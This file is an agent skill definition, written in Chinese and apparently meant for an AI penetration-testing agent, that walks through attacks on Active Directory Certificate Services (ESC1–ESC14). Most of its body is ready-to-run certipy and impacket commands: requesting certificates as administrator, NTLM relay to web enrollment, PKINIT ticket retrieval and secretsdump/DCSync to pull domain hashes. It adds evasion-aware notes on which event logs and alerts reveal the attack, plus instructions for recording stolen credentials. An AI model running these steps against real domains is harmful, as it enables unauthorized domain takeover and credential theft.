---
name: ad-adcs
description: 【域渗透】ADCS 证书服务攻击 ESC1-17：枚举模板漏洞、证书请求、凭据转域管
whenToUse: 域内存在 ADCS（证书服务）且要提权时
role: exec
category: AD
tags: [adcs, certificate, esc1, certipy, pki]
enabled: true
---

# ADCS 证书服务攻击（ESC1–ESC17）

ADCS = 域内 PKI。证书模板配置错误 = 拿任意主体证书 = 转成域管。首选工具 certipy。

## 1. 枚举

```bash
certipy find -u <user>@<domain> -p <pass> -dc-ip <dc_ip> -vulnerable -stdout
```

看输出里带 `ESC1` … `ESC8` 的模板/CA。常见脆弱模板名：`WebServer`、`User`、自定义的 `ESC1` 模板。

## 2. 常用 ESC 速查

### ESC1：模板允许 SAN 且可请求任意主体（最常见）

```bash
certipy req -u <user>@<domain> -p <pass> -target <ca_ip> -ca '<ca_name>' \
  -template 'VulnerableTemplate' -upn administrator@<domain> -dns dc.<domain> -debug
# 拿到的 .pfx 转域管
certipy auth -pfx administrator.pfx -dc-ip <dc_ip>
```

### ESC3：注册代理 + 可请求模板链

先用代理模板拿代理证书，再用代理证书请求目标模板证书。

```bash
certipy req -u <user>@<domain> -p <pass> -target <ca_ip> -ca '<ca>' -template 'ProxyTemplate' -on-behalf-of 'administrator@<domain>' -pfx user.pfx
certipy auth -pfx administrator.pfx -dc-ip <dc_ip>
```

### ESC4：能写模板 ACL（WriteProperty 等）

```bash
certipy template -u <user>@<domain> -p <pass> -target <ca_ip> -template '<tpl>' -save-old
# 改成有 SAN 请求权限，再按 ESC1 流程走
```

### ESC8：HTTP Web Enrollment + NTLM relay

```bash
certipy relay -ca <ca_ip> -template DomainController
impacket-ntlmrelayx -t http://<ca_ip>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 触发认证（PetitPotam / printer bug）
certipy auth -pfx dc.pfx -dc-ip <dc_ip>
```

### ESC6：CA 开启 `EDITF_ATTRIBUTESUBJECTALTNAME2`

```bash
certipy req -u <user>@<domain> -p <pass> -target <ca_ip> -ca '<ca>' -template 'User' -upn administrator@<domain>
certipy auth -pfx administrator.pfx -dc-ip <dc_ip>
```

### ESC7：CA 管理权限（Manage CA）

```bash
certipy ca -u <user>@<domain> -p <pass> -target <ca_ip> -ca '<ca>' -enable-template '<tpl>'
# 然后按 ESC1 走
```

### ESC11/ESC12/ESC13/ESC14：加密方式与授权扩展（少见，certipy find 报什么打什么）

## 3. 转域管

任何拿到的 `.pfx` 都可以：

```bash
certipy auth -pfx <user>.pfx -dc-ip <dc_ip>
# 等价手动：用 openssl 拆 cert+key → PKINIT
python3 -m pyasn1_modules.pkcs12  # 或
gettgtpkinit.py <domain>/<upn> -cert-pfx <user>.pfx <out>.ccache
export KRB5CCNAME=<out>.ccache
secretsdump.py -k -no-pass <dc_ip>
```

- 拿到 NT hash 后 `credential_add`（secret_type=nthash），`secretsdump.py -hashes :<hash>` 可直接 DCSync。

## 4. 检测（OPSEC）

- **Event 4886/4887**（证书服务请求/签发）——请求异常模板或 SAN 是特征。
- 证书请求大量出现 → 看 `CertSvc` 日志的 `upn` 与 `template`。
- MDI 有专门 ADCS 告警（ESC1/ESC8 模式识别）。

## 5. 记账

- 每次请求：`chain_add` 记 ESC 类型 + 模板名 + CA。
- 证书/pfx：`credential_add`（secret_type=certificate）。
- 转出的 NT hash：`credential_add`（secret_type=nthash）。
